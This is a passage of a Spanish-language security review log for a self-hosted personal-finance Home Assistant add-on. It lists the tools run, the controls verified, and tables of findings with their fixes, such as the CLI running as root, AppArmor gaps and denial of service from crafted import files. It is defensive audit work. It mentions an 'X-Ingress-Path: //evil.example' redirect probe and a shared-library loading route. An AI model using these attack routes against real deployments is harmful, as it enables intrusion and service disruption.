semgrep (`.semgrep`, `p/python`, `p/secrets`) sobre `tests docs` sin hallazgos. Tests de
`tests/api/test_asvs_close.py`, `tests/packaging`, `tests/docs` y `tests/semgrep` en verde (79).
Trivy y pip-audit no se han ejecutado en local. Datos: en el diff no hay nombres de entidades,
IBAN ni ISIN reales (búsqueda por nombres de entidades y patrones); entidades, titulares y fondos
de `tests/e2e` y `docs/user` inventados («Banco Ficticio», «Gestora Inventada», «Ana Ejemplo»,
ISIN `QZ…`, «ACME PAYROLL»); el único identificador real es el espacio de nombres del propio
proyecto en GitHub, que ya estaba en `addon/config.yaml` y `docs/DECISIONS.md`. No se ha
comparado con `private/`, por norma.

Correcto:

- CLI (`app/cli.py`): sin red; la contraseña inicial (`secrets.token_urlsafe(12)`, 16 caracteres,
  72 h, cambio obligatorio) solo va a stdout y los logs a stderr sin ella (test
  `test_cli_reset_password_prints_a_random_password_audits_and_forces_a_change`); `audit_log`
  `password.reset` con actor `system` y `via: cli`; cierra las sesiones del usuario; sin
  `/data` no crea nada (código 2). Solo la ejecuta quien ya tiene acceso al contenedor.
- Avisos de credenciales: solo `kind` y `at` (UTC, 16 caracteres), por usuario, borrados al
  mostrarse, sin secretos; plantillas con autoescape. Casilla de mostrar contraseña creada con DOM
  (`createTextNode`, sin `innerHTML`), sin nombre (no se envía), se deshace al enviar y en
  `pagehide`; CSP sin cambios.
- `Content-Disposition: attachment` en toda respuesta `application/json` (también errores) y no en
  páginas HTML.
- Arranque: base de datos dañada → `E_DB_CORRUPT`; migración fallida → `E_DB_MIGRATION`; solo el
  tipo de excepción en el log, sin ruta ni texto de SQLite; código de salida 1.
- Flujos de trabajo: `permissions: {}` por defecto y mínimos por trabajo; `release.yml` solo con
  etiquetas `v*`, versión validada con expresión cerrada, commit en `main`, valores no confiables
  por `env` (sin inyección de plantillas), acciones por SHA, binarios con SHA-256, imagen por
  digest y Trivy antes de etiquetar; firma y atestación keyless con cosign desactivadas en
  repositorio privado (Rekor no recibe nada); artefactos (`out/*`: digests y SBOM CycloneDX de la
  imagen) sin datos del repositorio fuera de lo que la imagen contiene; `nightly.yml` solo lee.
  `.dockerignore` con lista blanca (nada de `private/` ni `.git` en ninguna imagen).
- `tests/e2e/journey_env.py`: el proxy Ingress simulado solo existe en tests, escucha en
  `127.0.0.1` y borra las cabeceras de identidad del cliente. `tests/deploy` usa la demo inventada.
- Muestra de §7 (30 filas «cumplido»: 1.5.3, 1.6.3, 1.9.2, 1.12.2, 2.1.1, 2.1.12, 2.2.1, 2.2.3,
  2.4.1, 2.5.3, 2.5.5, 2.5.6, 3.2.1, 3.3.1, 3.3.2, 3.4.1, 3.4.3, 4.2.2, 5.1.4, 5.2.4, 5.3.3,
  12.1.1, 12.4.1, 12.5.2, 14.1.3, 14.3.3, 14.4.2, 14.5.3, 7.1.2, 7.2.1): el código citado existe y
  los tests afirman la propiedad. Las 252 referencias `tests/…::test_…` de las filas «cumplido»
  existen.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F6-M1 | Media | La CLI se ejecuta como **root** en el add-on: la imagen `addon` es `USER root` (`docker/Dockerfile:72`, D-04), `docker exec` usa ese usuario y AppArmor concede `dac_override`; `app/cli.py:49-59` abre `/data/caudal.db` y lee `pepper.key` (`read_bytes`, sigue enlaces) como root. Contradice D-04/F5-M2 («root nunca abre un fichero que la aplicación pudo sustituir», `docker/entrypoint.sh:7`): una aplicación comprometida puede dejar enlaces o una base de datos manipulada que root abre, y SQLite puede crear como root ficheros auxiliares (`-journal`, `-wal`, `-shm`) que luego la aplicación (UID 10001) no puede escribir. `docs/OPERATIONS.md` §2 habla de «la shell del add-on», que no existe (hace falta el add-on SSH sin modo protegido y `docker exec`) | Abierto. Corrección: al empezar `main()`, si `os.geteuid() == 0`, volver a ejecutarse con `/opt/caudal/drop.sh` (o negarse con código 2 y el mensaje de cómo hacerlo); documentar `docker exec <contenedor> /opt/caudal/drop.sh python -m app.cli …`; test de que como root no se abre la base de datos |
| F6-M2 | Media | El trabajo `semgrep` del CI falla: `package_managers.dependabot.dependabot-missing-cooldown` en las 4 entradas de `.github/dependabot.yml:8, 15, 22, 29`. Sin espera, Dependabot propone versiones recién publicadas (paquetes maliciosos retirados a las pocas horas) | Abierto. Corrección: `cooldown: {default-days: 7}` en cada entrada. Además, Dependabot no regenera bien los hashes de un `requirements-*.txt` compilado con `uv pip compile` (cabecera distinta de pip-compile): comprobar el primer PR o actualizarlos a mano |
| F6-M3 | Media | `actions/attest-build-provenance` (`release.yml:171-176`) no está disponible en repositorios privados fuera de GitHub Enterprise Cloud (el repositorio está en un plan sin protección de rama, §7 1.10.1): el paso fallará **después** de subir y etiquetar las imágenes (`:145-152`), así que no habrá artefacto ni release de GitHub, y la compensación que citan 1.14.2, 10.3.1 y `docs/RELEASE.md` mientras el repositorio sea privado («queda la procedencia de GitHub, `gh attestation verify`») no existirá | Abierto. Corrección: condicionar el paso como la firma (`if: ${{ !github.event.repository.private }}`) o aceptar el fallo; etiquetar al final; corregir 1.14.2, 10.3.1 y `docs/RELEASE.md` (en privado solo quedan el digest y `SHA256SUMS`, con acceso autenticado a GHCR) |
| F6-M4 | Media | `docs/BACKUP.md` y `docs/user/{es,en}/13-backup-restore.md` no avisan de que la copia contiene la base de datos completa sin cifrar **y** las claves (`pepper.key`, `secret.key`, `provider_keys.json` con claves de API, `tls/` con la clave privada). Solo `15-privacy-security.md` dice «protege tus copias». Es más sensible que la exportación, que sí lleva aviso obligatorio (LCE-I3) | Abierto. Corrección: aviso destacado en los tres documentos (guardar cifrada, permisos `0600`/`0700`, no sincronizar sin cifrar en la nube; en Home Assistant, copias cifradas y la clave de emergencia aparte) |
| F6-B1 | Baja | `scripts/make_local_addon.sh:43` copia el árbol de trabajo `app/` con `cp -R`, incluidos ficheros no versionados e ignorados (hoy tres `.DS_Store`); cualquier fichero dejado en `app/` durante pruebas locales (por ejemplo, algo derivado de `private/`) acabaría en la carpeta y en la imagen construida en Home Assistant. `cp -R` copia los enlaces como enlaces (no los sigue) | Abierto. Corrección: `git -C "$REPO" archive HEAD app pyproject.toml uv.lock README.md .dockerignore docker/… \| tar -x -C "$OUT"` (solo lo confirmado), o negarse si `git status --porcelain --ignored app` no está vacío; test de que el contenido coincide con `git ls-files` |
| F6-B2 | Baja | Un invitado nunca ve el recuento de intentos fallidos (ASVS 2.2.3): `home_notices` lo consume (`app/api/services.py:123`) pero `app/api/routes/system.py:98-100` solo pasa `credential_changes` a la portada de invitado | Abierto. Corrección: pasar también `previous_failed_logins` al contexto de invitado y mostrarlo en `guest_home.html` |
| F6-B3 | Baja | §7: 7.1.1, 7.1.4 y 7.3.1 dicen «cumplido (fase 1)» sin citar test, aunque existen (`tests/db/test_logging.py::test_free_text_and_sensitive_strings_are_never_emitted`, `::test_structure_and_correlation`, `tests/integration/test_sentinel_logs.py::test_sentinels_never_logged`); el párrafo inicial de §7 aún dice que las filas de publicación están «en curso», pero ya son «cumplido» o «desviación temporal» | Abierto. Corrección: citar los tests y actualizar el párrafo |
| F6-I1 | Info | Los avisos de credenciales los ve quien inicia sesión primero: tras un restablecimiento, quien tenga la contraseña inicial. Inherente sin correo (D-02); el `audit_log` conserva el rastro | Aceptado |
| F6-I2 | Info | `docs/user/*/01-installation.md` indica añadir el repositorio de GitHub en Home Assistant y habla de la imagen oficial publicada; con el repositorio y los paquetes privados no funciona sin credenciales. Correcto como documentación futura; el camino actual es `scripts/make_local_addon.sh` (`docs/RELEASE.md`) | Recomendado: una nota de «aún no disponible» |
| F6-I3 | Info | Cualquiera con permiso de escritura puede subir una etiqueta `v*` (la comprobación de `main` limita qué se publica, no quién). Las reglas de etiquetas no están disponibles en el plan actual en privado | Activar las reglas de etiquetas al publicar el repositorio |

Sin hallazgos críticos ni altos: la fase no queda bloqueada por seguridad. F6-M2 hace fallar el CI
y debe corregirse antes de cerrar la fase; F6-M1, F6-M3 y F6-M4 deberían corregirse antes de la
primera etiqueta `v*` o de probar la CLI en Home Assistant.

### 8.8 Revisión de 0.1.0.dev1 (2026-12-22)

Alcance: cambios sin confirmar de `claude/project-thread-z41p30` (incluidos los no versionados) y
`29fb11a..97f30ce` (modos en `docker/Dockerfile`, perfil AppArmor con `file,`). Herramientas:
ruff (con `S`), `ruff format`, mypy y bandit sobre los 17 ficheros Python cambiados, sin hallazgos;
semgrep (`.semgrep`, `p/python`, `p/secrets`, `p/owasp-top-ten`, `r/python.sqlalchemy`,
`r/python.lang.security`, `p/dockerfile`) sobre lo cambiado en `app`, `docker` y `addon`, sin
hallazgos; gitleaks sobre el diff, los no versionados y los 3 commits, sin fugas; pip-audit y Trivy
no ejecutados (sin cambios de dependencias: `uv.lock` solo cambia la versión propia). 85 tests
dirigidos en verde. Datos de tests y documentación inventados; no se ha consultado `private/`.

Correcto: sin scripts, estilos ni manejadores en línea (Alpine `navGroup` solo con referencias a
propiedades); DOM con `textContent`/`setAttribute`; plantillas con autoescape (`tojson` en
`i18n-data`; textos `W_*` y etiquetas de campo solo para `viewer`); campos nuevos en rutas que ya
exigen CSRF y `admin` (`/settings`, `/profiles/new`, `/import/{id}/resolve`, commit y reversión);
`default_country` legible por `viewer` (dato no sensible); validación cerrada de los ajustes nuevos
(patrón y `Decimal` ≤ 100) y de `delimiter`/`encoding`/`quote` (`Literal`); `Decimal` en umbrales,
tolerancias y variaciones de precio; sin logs nuevos y auditoría solo con recuentos; migración 0007
con prueba de conservación de enlaces, secuencia e índice y truncado en la bajada; `chmod 0555/0444`
de ficheros de root no escribibles por UID 10001.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F7-M1 | Media | AppArmor (`addon/apparmor.txt:25`): `file,` concede `rwlkmix` en todo lo no denegado. Quedan escribibles **y ejecutables** para UID 10001 `/dev/shm` y `/var/tmp` (1777), y para root, antes de `drop.sh`, `/var`, `/run`, `/home`, `/srv`, `/mnt`; `deny /data/** x` y `deny /tmp/** x` no cubren `m` (cargar con `ctypes` una `.so` dejada en `/data` o `/tmp`); `/sys` pasa a ser legible. El comentario del perfil («nothing outside /data and /tmp is writable, nothing in them executes») no es cierto y la aserción `writable` de `tests/packaging/test_addon.py` es vacía con `file,`. La forma `file,` + denegaciones es aceptable en un add-on de HA, pero pierde parte de CON-E3 frente al perfil anterior | Corregido (2026-12-22). Corrección: `deny /{data,tmp,var,run,dev/shm,home,root}/** mx,` y `deny /{run,home,srv,mnt,media}/** wl,` (no denegar escritura en `/var/tmp`: SQLite la usa para temporales si es escribible); corregir el comentario; test con esas reglas; **[V]** en HA OS: arranque, importación (lector en proceso hijo), copia `backup_pre`/`backup_post` y MQTT |
| F7-M2 | Media | Sensor `price_alert` (`app/mqtt/sensors.py:46`) activado por defecto: con MQTT ya activo y la lista de sensores por defecto aparece tras actualizar sin consentimiento. Sus atributos (`app/mqtt/payloads.py:818-828`: `change_pct` con 2 decimales y `price_date`) permiten deducir, cruzando con precios públicos, qué instrumento tiene o vigila el hogar; los ven todos los usuarios de HA, incluidos los `guest` de Caudal (MQT-I1, MQT-I3) | Corregido (2026-12-22). Corrección: `default_enabled=False` con el aviso de MQT-I3 al activarlo; quitar `change_pct` y `price_date` (o redondear a entero) y dejar `count` y `direction`; test de la lista exacta de claves de atributos |
| F7-B1 | Baja | `app/imports/readers/csv_detect.py:49` cambia `csv.field_size_limit` **global** en el proceso web (fuera del lector aislado): tras usar el asistente, el límite de `app/prices/csvparse.py:14` (4096, fijado solo al importar) pasa a 32 768 (comprobado). Además `detect_encoding` decodifica el fichero completo (hasta 20 MiB, hasta 3 veces) en el proceso web | Corregido (2026-12-22). Corrección: no tocar el límite global (contar campos sin `csv` o restaurarlo bajo un cerrojo) y fijar el límite en cada llamada de `csvparse.read_rows`; decodificar solo un prefijo (p. ej. 1 MiB, con la tolerancia de corte ya existente) |
| F7-B2 | Baja | `app/web/static/js/app.js` (apertura por hash): `decodeURIComponent` sin `try`; un enlace con `#%` lanza `URIError` en el nivel superior y aborta el resto de la inicialización (formularios JSON con CSRF, manejadores HTMX, `navMenu`/`navGroup`) | Corregido (2026-12-22). Corrección: `try/catch` y aceptar solo ids `^[A-Za-z0-9_-]{1,64}$` |
| F7-B3 | Baja | Integridad (`app/imports/opening_move.py:94`): con movimientos encadenados (B mueve el saldo inicial de A; C, más antiguo, mueve el de B), revertir B restaura el de A mientras sigue el de C: dos saldos iniciales y caja duplicada. `restore_openings` solo comprueba colisión de id y `dedupe_key` | Corregido (2026-12-22). Corrección: en `rollback`, rechazar (`E_BATCH_CONFLICT`) si otro lote confirmado guarda en `moved_openings` una fila con `import_batch_id` del lote que se revierte; test del encadenamiento |
| F7-I1 | Info | Tras revertir, `import_batch.state` conserva `moved_openings` (importe y fecha del saldo) en un lote `rolled_back` | Corregido (2026-12-22). Recomendado: `batch.state = "{}"` al revertir |
| F7-I2 | Info | `app/web/static/js/profiles.js` (`fieldHelp("_label").replace("{0}", cabecera)`): los patrones `$&`, `$'` de una cabecera del fichero se interpretan; solo afecta al texto de `aria-label` | Corregido (2026-12-22). Recomendado: reemplazo con función |
| F7-I3 | Info | Sin test de que un `guest` no recibe textos `W_*` ni `fields` en `i18n-data` | Corregido (2026-12-22). Recomendado: test |

Sin hallazgos críticos ni altos: el cambio no queda bloqueado por seguridad. F7-M1 y F7-M2
deberían corregirse antes de publicar 0.1.0.dev1 en Home Assistant.

### 8.9 Revisión de 0.1.0.dev2 (2026-12-22)

Alcance: `origin/main..d4ee9de` (SPEC §6.6, §9 y §10.1; migración 0008) y los cambios sin
confirmar de `claude/project-thread-z41p30`, incluidos los no versionados (`MatchService`,
`match_preview`, rutas `matches_routes.py` y `preview_view.py`, página de instrumento, plantillas
`transfers/`, `imports.js`, `movements.js`). Herramientas: ruff (con `S`), `ruff format`, mypy y
bandit sobre los 41 ficheros Python cambiados, sin hallazgos; semgrep (`.semgrep`, `p/python`,
`p/secrets`, `r/python.sqlalchemy`, `r/python.lang.security`) sobre `app/` cambiado y las
plantillas y JS nuevos, sin hallazgos; gitleaks sobre los 2 commits, el diff y los no versionados,
sin fugas; pip-audit y Trivy no ejecutados (`uv.lock` solo cambia la versión propia). 59 tests
dirigidos en verde (`test_matches_routes`, `test_match_service`, `test_movement_match`) y una
medición propia de `find_matches`. Datos de tests inventados («Banco Inventado», «Qz Fund»,
centinelas); no se ha consultado `private/`. Amenazas nuevas: SUB-D6, LCE-I5, INC-T3 a INC-T5 e
INC-E2.

Correcto: claves con forma fija y acotada (`parse_match_key`, 400); toda escritura revalida en
`BEGIN IMMEDIATE` la elegibilidad y la relación en el servidor (`stored_legs`/`stored_ops` con las
condiciones de §6.6.1; una clave con los lados cambiados de orden, una pata ya emparejada o una
operación como pata se rechazan); en la importación al menos un lado es fila del fichero y la
operación de un cargo está guardada, así que la importación no puede absorber líneas guardadas;
firma de los lados guardados y `E_MATCH_STALE` en la confirmación (estricta, dentro de la
transacción); `E_BATCH_HAS_MATCHES` cubre `first_id`, `second_id` y `absorbed_batch_id` (también en
la reversión de Portfolio Performance); `detach_openings` ya rechaza aperturas con pareja; guardia
`E_MOVEMENT_HAS_MATCH` en borrar, desemparejar y en los campos bloqueados de `update`; `original`
con modelo cerrado, CHECK `json_valid` y ≤ 8 KiB (el máximo real con los límites de `movement` es
≈ 4,5 KiB); auditoría `match.*` solo con ids, enumeraciones y origen, y filas automáticas solo con
nombres de columna; logs con `match_id` y `kind`; niveles `V`/`A` con `require_viewer`/
`require_admin` repetidos en el servicio y CSRF en los formularios (`action_button`) y en
`imports.js`; plantillas sin `style=`, `x-html`, `hx-on` ni `|safe`, descripciones con autoescape y
claves solo con caracteres de la forma fija en `data-*`; JS con `textContent`; página de
instrumento con `Decimal`, precio de referencia ≠ 0, factores de desdoblamiento enteros ≥ 1 por
CHECK, `E_FX_MISSING` reducido a código y fecha.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F8-A1 | **Alta** | DoS por coste cuadrático (SUB-D6). `find_matches` (`app/imports/matching.py:278-302`) evalúa cada elemento contra **toda** la ventana de su grupo (divisa, importe) y guarda todos los pares en `candidates`. Medido en el equipo de desarrollo: 6 000 filas de ±1,00 el mismo día en dos cuentas → 51 s y 2,8 GiB de RSS; 10 000 filas de una sola cuenta (ningún par válido, solo llamadas a `relation`) → 12,6 s; el límite de filas es 100 000 (≈ 20 min por cálculo; con dos cuentas, memoria agotada). Un solo fichero hostil basta (§4.1: todo fichero es hostil). Se ejecuta en el proceso web, fuera del sandbox: al subir (`plan_matches`, `app/imports/match_preview.py:298`), dos veces por `resolve` (`app/imports/service.py:539-541` y `_refresh`), en `get_preview` y en la confirmación **dentro de `BEGIN IMMEDIATE`** (`service.py:678`), bloqueando toda escritura; y, con esos movimientos ya guardados (≤ `SCAN_MAX`), dos veces por cada carga de `GET /transfers/candidates` por cualquier `viewer` (`app/api/routes/matches_routes.py:119-127`) | Corregido (2026-12-22): presupuesto `MATCH_PAIR_BUDGET` y como mucho 6 candidatos por elemento; 100 000 filas en < 1 s. Corrección: presupuesto fijo de evaluaciones de pares (p. ej. `MATCH_PAIR_BUDGET = 200 000`) y, por elemento, como mucho `AMBIGUOUS_SHOWN + 1` candidatos guardados (recorrer la ventana desde la fecha más cercana hacia fuera para conservar los más próximos); al superar el presupuesto, resultado truncado (`W_MATCH_TRUNCATED` / `W_SCAN_TRUNCATED`) sin propuestas; test de tiempo y memoria con 100 000 filas idénticas (≤ 1 s) y con 20 000 movimientos guardados degenerados en la pantalla |
| F8-B1 | Baja | Tope solo por consulta en el universo de la vista previa (`app/imports/match_preview.py:198-205`): con muchos importes distintos se hacen 2 × ⌈importes/500⌉ consultas de hasta 4 999 filas cada una sin marcar truncado (cientos de miles de filas en memoria si la base es grande) | Corregido (2026-12-22). Corrección: tope total (`MATCH_LOOKUP_MAX` acumulado sobre todas las consultas) que active `W_MATCH_TRUNCATED` |
| F8-B2 | Baja | La pantalla calcula `scan` dos veces por petición (secciones `proposals` y `ambiguous` para los recuentos) y otra vez en cada cambio de pestaña HTMX (`matches_routes.py:119-127`); `dismissed_pairs` hace hasta 40 consultas por cálculo | Corregido (2026-12-22). Corrección: un único `scan` por petición del que salgan la sección pedida y los recuentos |
| F8-B3 | Baja | `anticipate._with_matches` (`app/imports/anticipate.py:203-213`) busca la pareja de cada pata convertida recorriendo todas las aceptadas: O(patas × aceptadas), hasta 10 000 × 5 000 por vista previa | Corregido (2026-12-22). Corrección: diccionario id sintético → pareja construido una vez |
| F8-B4 | Baja | Integridad de la decisión: `preview_view._file_rows` (`app/api/routes/preview_view.py:74-99`) muestra para las filas del fichero la cuenta del lote (`batch.account_id`), el tipo por signo y la categoría propuesta; en un extracto con cuenta por fila el administrador ve otra cuenta (o «-») al aceptar un traspaso. `Importer.match_rows`/`describe_rows`, que usan la cuenta y la categoría reales del elemento, no se usan en ninguna ruta | Corregido (2026-12-22). Corrección: construir los lados con `describe_rows` (o con `item.account_id` y `pre_category`) |
| F8-I1 | Info | `instrument_detail` (`app/api/routes/masters.py`, llamada a `price_changes`) descarta los días con desdoblamientos en conflicto (`split_proportions` → `None`): la variación se calcula sin ajustar y sin aviso | Corregido (2026-12-22). Recomendado: `change = None` con un motivo propio (p. ej. `split_conflict`) si hay un conflicto entre la referencia y el último precio |
| F8-I2 | Info | `_position_view` (`masters.py`) suma `cost_base` y `unrealized_base` omitiendo los `None`: un total parcial se presenta como total | Corregido (2026-12-22). Recomendado: «—» si alguna posición no tiene coste |
| F8-I3 | Info | `downgrade` de 0008 borra `movement_match`: las líneas absorbidas y los valores originales se pierden y las conversiones quedan sin posibilidad de deshacer (documentado en la migración) | Aceptado para 0.1.0.dev2, revisar antes de 1.0. Recomendado: rechazar la bajada si hay filas `applied`, o anotarlo en `docs/OPERATIONS.md` |
| F8-I4 | Info | La exportación completa incluye `movement_match.original` con descripción y contraparte de líneas ya borradas de `movement` (LCE-I5) | Aceptado para 0.1.0.dev2, revisar antes de 1.0. Recomendado: mencionarlo en el aviso de exportación |

**Hay un hallazgo alto (F8-A1): el cambio queda bloqueado por seguridad hasta corregirlo.** Los
bajos e informativos no bloquean; F8-B1 y F8-B2 conviene corregirlos junto con F8-A1.

### 8.10 Revisión de 0.1.0.dev3 (2026-12-22)

Alcance: el commit `43096a0` (SPEC §4.2, §5.8, §5.11, §5.12, §9 y §14.1) y los cambios sin
confirmar de `claude/project-thread-z41p30`, incluidos los no versionados (migración 0009,
`app/forecast/`, `app/reports/`, `app/cashflow/counted.py` y `keys.py`, `app/core/calc/forecast.py`,
`planned_links.py`, `recurring.py` y `reports.py`, rutas `forecast_routes.py` y `reports_routes.py`,
filtros nuevos de `/movements`, plantillas `forecast/` y `reports/`, `forecast.js` y `reports.js`).
Herramientas: ruff (con `S`), `ruff format` y bandit sobre los 72 ficheros Python cambiados, sin
hallazgos (bandit: solo `B101`/`B311` en `demo/`, permitidos); semgrep (`.semgrep`, `p/python`,
`p/secrets`, `p/owasp-top-ten`, `r/python.lang.security`, `r/python.sqlalchemy`) sobre `app/`
cambiado, plantillas y JS nuevos: **un resultado bloqueante en CI** (F9-B3, falso positivo);
gitleaks sobre `43096a0`, el diff sin confirmar y los ficheros no versionados, sin fugas; pip-audit y
Trivy no ejecutados (sin dependencias nuevas; `uv.lock` solo cambia la versión propia). Tests
dirigidos: `test_forecast_reports`, `test_reports_security`, `test_reports_forecast_templates`,
`tests/calc/test_reports.py`, `tests/calc/test_forecast.py` y el de la migración 0009 (111 en
verde); sondas propias (no versionadas) de niveles, CSRF, redirecciones y cabeceras, y medidas de
coste con 100 000 movimientos inventados de contrapartes distintas. Datos de tests y demo
inventados («Bank», «Ana», «ACME …», «QZ …», centinelas); búsqueda de nombres de entidades, ISIN e
IBAN en todo el diff sin resultados; no se ha consultado `private/`. Amenazas nuevas: WEB-T6,
LCE-T4, LCE-I6, INC-D2, INC-I3, INC-T6 e INC-E3 (cubren las n.º 13 a 16 de SPEC §14.1).

Correcto: **migración 0009** conserva id y columnas, `direction = 'expense'`, `amount_kind =
'fixed'`, `tracked_from` = fecha UTC de la migración; `downgrade` devuelve idénticas las filas de
gasto (test) y la pérdida está documentada; CHECK de forma de `counterparty_key` (64 hex), de
`months`, de rango en partidas fijas y `PRAGMA foreign_key_check` limpio. **Niveles**: los 31 `GET`
nuevos (páginas, `?tab=…`, `.json`, `HX-Request`, exportaciones y las tres 308) dan 403 a `guest`
con las tres variantes de cabecera y sin `Location`; los 10 `POST` dan 403 a `viewer` y a `admin`
sin token CSRF, en Ingress e independiente; los `POST /planned-expenses*` dan 404; los servicios
repiten `require_viewer`/`require_admin`. **308**: destino fijo con el prefijo de Ingress validado
por `valid_ingress_path` (un `X-Ingress-Path: //evil.example` se ignora). **Escrituras**: todas en
`BEGIN IMMEDIATE`, revalidan la relación de §5.8.4 y la ocurrencia en el servidor (`_check_link`),
la propuesta (`_detect`) y la unicidad (índices parciales); entradas con `extra="forbid"`,
`hide_input_in_errors`, importes `Decimal` acotados (< 10¹⁵, 4 decimales) y `months` canónico.
**Información**: `href` solo con ids, fechas, enumeraciones y claves de 64 hex (`app/reports/links.py`
con `urlencode`; el filtro `cp` exige `^[0-9a-f]{64}$`); ningún texto de contraparte en
`planned_item`, `forecast_dismissal`, URLs ni `audit_log`; la query string no se registra; los
porcentajes de titularidad se aplican con `Decimal` sin cuantizar y los enlaces llevan los filtros
de cuenta y titular. **Exportación**: prefijo `'` (también tras espacios iniciales), números como
números, nombre de fichero fijo con informe de lista cerrada, `no-store`, `nosniff`, `attachment`;
el XLSX propio solo tiene partes fijas, `inlineStr`, texto escapado y sin caracteres ilegales, sin
`<f>`, estilos, `sharedStrings` ni relaciones externas; `report.export` con `{"report", "format",
"rows"}`. **Frontend**: sin `style=`, `x-html`, `hx-on` ni `|safe` en las plantillas nuevas; el
Sankey es SVG con números calculados en el servidor y textos como contenido escapado; datos de
gráficos con `tojson` y `JSON.parse(textContent)`; `forecast.js` y `reports.js` solo asignan
`value`, `textContent` y atributos. **Cálculo**: todo `Decimal` (el único `CAST(amount AS REAL)` de
`/movements` solo compara el signo); ningún log nuevo; MQTT solo cambia la carga de partidas y el
sensor `planned_expenses` filtra gastos; la detección de recurrentes y los enlaces respetan
`RECUR_SCAN_MAX`, `LINK_SCAN_MAX`, `MATCH_PAIR_BUDGET` y `LINK_MAX_SPAN_DAYS` (pantalla de enlaces
0,19 s con 100 000 movimientos).

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F9-M1 | Media | Coste sin presupuesto de «Gastos fijos frente a variables» (INC-D2). `ReportCalculator.fixed_variable` (`app/core/calc/reports.py:736-740`) agrupa **todo el historial** (`MonthlyGroups(self._rows)`) y, por cada mes de la serie, `MonthlyGroups.at` (`app/core/calc/recurring.py:159-162`) evalúa la regla mensual para **todos los grupos**, tengan o no movimientos ese mes (4 `add_months` por grupo y mes): O(grupos × meses). Además, el servicio (`app/reports/service.py:748-756`) recorre todas las filas contadas por cada grupo de categoría fijo del último mes: O(grupos de categoría × historial). Medido: un fichero hostil de 100 000 filas (el límite) con contrapartes distintas → **13,3 s** por cada carga de `/reports/fixed-variable.json` con `months=36` (≈ 4,5 s con 12), de la pestaña HTML y de su exportación, por cualquier `viewer`, en el proceso web; varias pestañas abiertas o peticiones repetidas ocupan el pool de hilos y el GIL y degradan toda la aplicación; crece linealmente con cada fichero más | Corregido (2026-12-22): las filas se limitan a [primer mes de la serie − 3 meses, fin], en cada mes solo se evalúan los grupos con movimientos ese mes y el `href` usa un índice por categoría construido una vez; test con 100 000 movimientos de contrapartes distintas y 500 categorías (`tests/api/test_reports_perf.py`) |
| F9-B1 | Baja | Cargas sin acotar antes de los topes (INC-D2). `ReportsService._load` (`app/reports/service.py:218`) lee **todo** el historial contado (con su HMAC por texto distinto) en cada informe, aunque el periodo sea un mes (1,5 s por petición con 100 000 movimientos); igual `scenarios` (`app/forecast/service.py:238`) y la sección «Descartadas» (`service.py:491`), que lee todo el historial solo para poner etiquetas; `RECUR_SCAN_MAX` y `LINK_SCAN_MAX` (`service.py:395` y `691`) se comprueban **después** de cargar todas las filas, también dentro de `BEGIN IMMEDIATE` al aceptar o descartar propuestas y en «Aceptar todas»; el filtro `cp` de `/movements` (`app/api/routes/movements.py:149-194`) recorre todos los movimientos del intervalo (≤ 10 años) sin tope de filas | Corregido (2026-12-22): cada informe carga solo su periodo y sus márgenes (14 meses antes, o la referencia de la comparativa); escenarios, s_est y etiquetas de descartes cargan su ventana; `RECUR_SCAN_MAX` y `LINK_SCAN_MAX` se aplican con `LIMIT` en la consulta; el filtro `cp` lee como mucho 20 000 movimientos (400 `E_REPORT_RANGE`) |
| F9-B2 | Baja | `_apply` (`app/forecast/service.py:944-979`) revalida cada clave con `_check_link`, que llama a `load_counted(ids=[movement_id])` (`service.py:921`): por clave recarga **todos** los cambios de divisa, las categorías y la consulta `min(trade_date)` sobre los movimientos categorizables. Medido: 19 ms por clave con 100 000 movimientos y 9 000 cambios → ≈ 10 s para las 500 de «Aceptar todas las propuestas sin ambigüedad», dentro de `BEGIN IMMEDIATE` (bloquea importaciones y cualquier escritura) | Corregido (2026-12-22): los movimientos, cambios y categorías de la petición se cargan una vez y cada clave se revalida en memoria |
| F9-B3 | Baja | semgrep bloquea el CI: `python.lang.security.use-defused-xml.use-defused-xml` (`r/python.lang.security`, con `--error` sobre `app`) en `app/reports/xlsx_writer.py:16` (`from xml.sax.saxutils import escape`). Es un falso positivo (solo escapa, no analiza XML), pero el job falla. El comentario `# nosec B406 - only escapes, never parses` hace además que bandit avise «Test in comment: only is not a test name» por cada palabra | Corregido (2026-12-22): escape XML local en `xlsx_writer.py`, sin la importación ni el comentario `nosec`; semgrep sin hallazgos |
| F9-I1 | Info | `secret.key` firma los tokens CSRF (`"csrf\|…"`) y calcula las claves de contraparte (`"cp\0…"`, `"desc\0…"`): la separación de dominio por prefijo impide colisiones, pero un `viewer` obtiene HMAC de textos que controla un tercero (INC-T1) con la misma clave que protege CSRF | Recomendado antes de 1.0 (después obliga a migrar `planned_item.counterparty_key` y `forecast_dismissal`): subclave derivada, p. ej. `HMAC(secret.key, "caudal/cp-key/v1")` |
| F9-I2 | Info | `accept_proposal` (`app/forecast/service.py:603-625`) revalida que el grupo siga proponiéndose, pero no que lo haga con la misma regla (SPEC §5.8.3: «con la misma regla»); solo integridad, el `admin` revisa el formulario | Corregido (2026-12-22): la propuesta lleva su regla (`rule`, recurrencia y meses) y al aceptar se exige que el grupo siga proponiéndose con ella (409 `E_PROPOSAL_STALE`) |
| F9-I3 | Info | `GET /reports/export` escribe una fila de `audit_log` por descarga: un `viewer` puede hacer crecer `audit_log` (retención 730 días) y el `GET` tiene efecto lateral (WEB-D1 prevé límite de frecuencia por sesión en endpoints costosos, sin implementar) | Aceptado para 0.1.0.dev3; revisar con WEB-D1 antes de 1.0 |
| F9-I4 | Info | `downgrade` de 0009 pierde ingresos previstos, rangos, meses concretos, enlaces y descartes (documentado en la migración y en SPEC); `planned_item.months` no tiene CHECK de formato (solo longitud) y `planned_item_info` haría `int()` de un valor mal formado (solo alcanzable editando la base de datos a mano) | Corregido (2026-12-22): CHECK `ck_planned_item_months_fmt` en la migración 0009 (sin publicar) y en el modelo; la pérdida del `downgrade` sigue documentada |

**No hay hallazgos críticos ni altos: el cambio no queda bloqueado por seguridad.** F9-M1 es el
más cercano a bloquear (coste por petición de `viewer` que crece con un solo fichero hostil) y debe
corregirse antes de cerrar la fase, junto con F9-B1 y F9-B2 (mismo patrón: cargas y bucles sin
acotar en el proceso web y dentro de `BEGIN IMMEDIATE`); F9-B3 rompe el job de semgrep y hay que
resolverlo antes de integrar.

